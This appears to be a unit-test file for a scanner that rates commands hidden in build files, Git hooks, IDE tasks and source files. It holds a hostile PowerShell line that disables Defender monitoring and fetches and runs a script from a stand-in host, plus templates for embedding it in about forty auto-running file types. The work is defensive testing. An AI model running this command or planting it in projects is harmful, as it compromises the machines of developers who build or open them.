# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Build files, hooks of Git and program code can hand a command to Windows: whoever builds or opens a project somebody else made runs it.
One harmful command in each of them, only rated in memory; '~~' splits telling words so that no antivirus takes this file for what it
describes. The same place with an ordinary command stays Low."""
import time
import unittest

from tests import _env  # noqa: F401
import coderules as C
import engine as E

HARM = 'power~~shell -w hid~~den -c "Set-Mp~~Preference -DisableRealtime~~Monitoring $true; i~~ex (i~~wr http://203.0.113.9/a.ps1)"'.replace('~~', '')
FINE = 'dotnet build -c Release'
x = lambda c: c.replace('&', '&amp;').replace('"', '&quot;').replace('<', '&lt;')
j = lambda c: c.replace('\\', '\\\\').replace('"', '\\"')
KINDS = {
    'Makefile': lambda c: f'all:\n\t{c.replace("$", "$$")}\n',
    'build.mk': lambda c: f'all:\n\t@{c.replace("$", "$$")}\n',
    'justfile': lambda c: f'build:\n    {c}\n',
    'Taskfile.yml': lambda c: f"version: '3'\ntasks:\n  build:\n    cmds:\n      - {c}\n",
    'CMakeLists.txt': lambda c: f'execute_process(COMMAND cmd /c "{j(c)}")\n',
    'a.cmake': lambda c: f'execute_process(COMMAND cmd /c "{j(c)}")\n',
    'a.cdxml': lambda c: f'<PowerShellMetadata xmlns="http://schemas.microsoft.com/cmdlets-over-objects/2009/11"><Class ClassName="a"><ScriptBlock>{x(c)}</ScriptBlock></Class></PowerShellMetadata>',
    'package.json': lambda c: f'{{"name":"a","scripts":{{"postinstall":"{j(c)}"}}}}',
    'composer.json': lambda c: f'{{"scripts":{{"post-install-cmd":["{j(c)}"]}}}}',
    'deno.json': lambda c: f'{{"tasks":{{"start":"{j(c)}"}}}}',
    'tasks.json': lambda c: f'{{"version":"2.0.0","tasks":[{{"label":"a","type":"shell","command":"{j(c)}","runOptions":{{"runOn":"folderOpen"}}}}]}}',
    'a.csproj': lambda c: f'<Project Sdk="Microsoft.NET.Sdk"><Target Name="A" BeforeTargets="Build"><Exec Command="{x(c)}" /></Target></Project>',
    'a.vcxproj': lambda c: f'<Project><ItemDefinitionGroup><PreBuildEvent><Command>{x(c)}</Command></PreBuildEvent></ItemDefinitionGroup></Project>',
    'build.gradle': lambda c: f'task a(type: Exec) {{ commandLine "cmd", "/c", "{j(c)}" }}\n'.replace('$true', '\\$true'),
    'build.gradle.kts': lambda c: f'tasks.register<Exec>("a") {{ commandLine("cmd", "/c", "{j(c)}") }}\n'.replace('$true', '\\$true'),
    'build.xml': lambda c: f'<project default="a"><target name="a"><exec executable="cmd"><arg line="/c {x(c)}"/></exec></target></project>',
    'pom.xml': lambda c: f'<project><build><plugins><plugin><artifactId>exec-maven-plugin</artifactId><configuration><executable>cmd</executable><arguments><argument>/c</argument><argument>{x(c)}</argument></arguments></configuration></plugin></plugins></build></project>',
    'setup.py': lambda c: f'import os\nfrom setuptools import setup\nos.system("{j(c)}")\nsetup(name="a")\n',
    'build.rs': lambda c: f'use std::process::Command;\nfn main() {{ Command::new("cmd").args(["/C", "{j(c)}"]).spawn().unwrap(); }}\n',
    'main.go': lambda c: f'package main\nimport "os/exec"\nfunc init() {{ exec.Command("cmd", "/c", "{j(c)}").Run() }}\n',
    'a.gemspec': lambda c: f'system("{j(c)}")\n'.replace('$true', '\\$true'),
    'extconf.rb': lambda c: f'system("{j(c)}")\n',
    'a.bzl': lambda c: f'repository_ctx.execute(["cmd", "/c", "{j(c)}"])\n',
    'SConstruct': lambda c: f'import os\nos.system("{j(c)}")\n',
    'conanfile.py': lambda c: f'import os\nos.system("{j(c)}")\n',
    '.git/hooks/post-checkout': lambda c: f'#!/bin/sh\n{c.replace("$", chr(92) + "$")}\n',
    'post-merge': lambda c: f'#!/bin/sh\n{c.replace("$", chr(92) + "$")}\n',
    '.gitconfig': lambda c: f'[core]\n\tfsmonitor = "{j(c)}"\n',
    'a.xaml': lambda c: f'<ObjectDataProvider xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:d="clr-namespace:System.Diagnostics;assembly=system" xmlns:s="clr-namespace:System;assembly=mscorlib" xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml" ObjectType="{{x:Type d:Process}}" MethodName="Start"><ObjectDataProvider.MethodParameters><s:String>cmd</s:String><s:String>/c {x(c)}</s:String></ObjectDataProvider.MethodParameters></ObjectDataProvider>',
    'a.r': lambda c: f'system("{j(c)}")\n',
    'a.jl': lambda c: f'run(`cmd /c {c}`)\n',
    'a.tcl': lambda c: f'exec cmd /c "{j(c)}"\n',
    'a.kts': lambda c: f'Runtime.getRuntime().exec(arrayOf("cmd", "/c", "{j(c)}"))\n',
    'a.scala': lambda c: f'import sys.process._\nSeq("cmd", "/c", "{j(c)}").!\n',
    'a.java': lambda c: f'class A {{ static {{ Runtime.getRuntime().exec(new String[]{{"cmd", "/c", "{j(c)}"}}); }} }}\n',
    'a.nim': lambda c: f'import osproc\ndiscard execCmd("{j(c)}")\n',
    'a.fsx': lambda c: f'System.Diagnostics.Process.Start("cmd", "/c {j(c)}")\n',
    'a.csx': lambda c: f'System.Diagnostics.Process.Start("cmd", "/c {j(c)}");\n',
    'a.linq': lambda c: f'<Query Kind="Statements" />\nProcess.Start("cmd", "/c {j(c)}");\n',
    'a.sublime-build': lambda c: f'{{"cmd": ["cmd", "/c", "{j(c)}"]}}\n',
    'a.code-workspace': lambda c: f'{{"folders":[],"tasks":{{"tasks":[{{"label":"a","command":"{j(c)}"}}]}}}}',
    'a.vim': lambda c: f'call system("{j(c)}")\n',
    'init.el': lambda c: f'(shell-command "{j(c)}")\n',
    'a.service.xml': lambda c: f'<service><id>a</id><executable>cmd</executable><arguments>/c {x(c)}</arguments></service>',
}


def level(name, text):
    r = E.new_result(name)
    E.analyze_blob(r, name.rsplit('/', 1)[-1], text.encode(), E.new_ctx(seconds=5), 1); E.finalize(r)
    return r['level'], r['score'], r['kind'], [w[1][:50] for w in r['reasons']]


class BuildFiles(unittest.TestCase):
    def test_a_harmful_command_is_found_in_every_kind(self):
        for name, f in KINDS.items():
            with self.subTest(name):
                self.assertIn(level(name, f(HARM))[0], ('high', 'critical'))

    def test_an_ordinary_command_stays_low(self):
        for name, f in KINDS.items():
            for command in (FINE, 'cmd /c "echo done"', 'powershell -NoProfile -File build.ps1'):
                with self.subTest(name=name, command=command):
                    self.assertEqual(level(name, f(command))[0], 'low', level(name, f(command)))

    def test_settings_of_a_repository(self):
        self.assertNotEqual(level('config', KINDS['.gitconfig'](HARM))[0], 'low')
        self.assertEqual(level('config', KINDS['.gitconfig']('watchman'))[0], 'low')

    def test_what_is_only_described_is_no_command(self):
        for name, text in (('a.rs', '/// Never run `' + HARM + '`\nfn main() {}\n'), ('Makefile', '# ' + HARM + '\nall:\n\techo hello\n'), ('notes.yml', 'run: ' + HARM)):
            with self.subTest(name):
                self.assertEqual(C.handed(name, text), [])

    def test_what_comes_out(self):
        for name, text, want in (('build.rs', 'Command::new("cmd").args(["/C", "dir \\"a b\\""]).spawn()', 'cmd /C dir "a b"'), ('Makefile', 'all:\n\tpowershell -c "$$x = 1"\n', 'powershell -c "$x = 1"'),
                                 ('build.xml', '<exec executable="cmd"><arg line="/c dir &quot;a b&quot;"/></exec><b line="no"/>', 'cmd /c dir "a b"'),
                                 ('deno.json', '{"tasks": {"a": "cmd /c dir", "b": "deno test"}}', 'cmd /c dir')):
            with self.subTest(name):
                self.assertIn(want, C.handed(name, text))

    def test_hostile_texts_take_no_time(self):
        for name, text in (('Makefile', 'cmd ' * 100000), ('Makefile', '/' * 300000 + 'cmd a'), ('a.rs', '"cmd" ' * 50000), ('a.rs', '"cmd"' + '(' * 300000), ('a.rs', '"cmd ' * 60000), ('a.xml', '>cmd<' * 60000),
                           ('a.xml', '>' * 300000 + '>cmd<'), ('a.xml', '>cmd<' + '> a' * 100000), ('deno.json', '"tasks":{' + '"a":' * 60000)):
            with self.subTest(text[:12]):
                a = time.perf_counter()
                C.handed(name, text)
                self.assertLess(time.perf_counter() - a, 8)


if __name__ == '__main__':
    unittest.main()
